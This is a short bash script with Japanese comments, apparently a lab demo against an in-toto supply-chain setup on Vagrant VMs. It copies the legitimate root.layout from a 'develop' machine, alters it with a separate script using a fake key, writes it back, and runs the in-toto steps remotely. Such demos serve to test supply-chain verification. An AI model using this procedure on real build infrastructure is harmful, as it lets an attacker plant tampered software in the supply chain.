#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER_LAYOUT=/home/vagrant/scudo/attacker/ecu01

# develop VM で正規Layout fileの中身を確認
ssh vagrant@develop "python3 scudo/check_metadata.py --layout"
read -p "Enterキーを押すと次の処理に進みます。"

# develop VMから正規のroot.layoutを取得
echo "develop VMからroot.layoutを取得"
scp vagrant@develop:${DEVELOP_LAYOUT}/root.layout ${ATTACKER_LAYOUT}/

echo "取得したroot.layoutを改ざん(鍵あり)"
python3 ecu01/surreptitious_changes_layout.py fake_key

# develop VMに改ざん済みroot.layoutを格納
echo "develop VMに改ざん済みroot.layoutを格納"
scp ${ATTACKER_LAYOUT}/root.layout vagrant@develop:${DEVELOP_LAYOUT}/

# develop VM で改ざん済みLayout fileの中身を確認
ssh vagrant@develop "python3 scudo/check_metadata.py --layout"
read -p "Enterキーを押すと次の処理に進みます。"

# develop VM でStepをリモート実行
echo develop VM でStepをリモート実行
chmod +x run_intoto_all.sh
ssh vagrant@develop "run_intoto_all.sh"
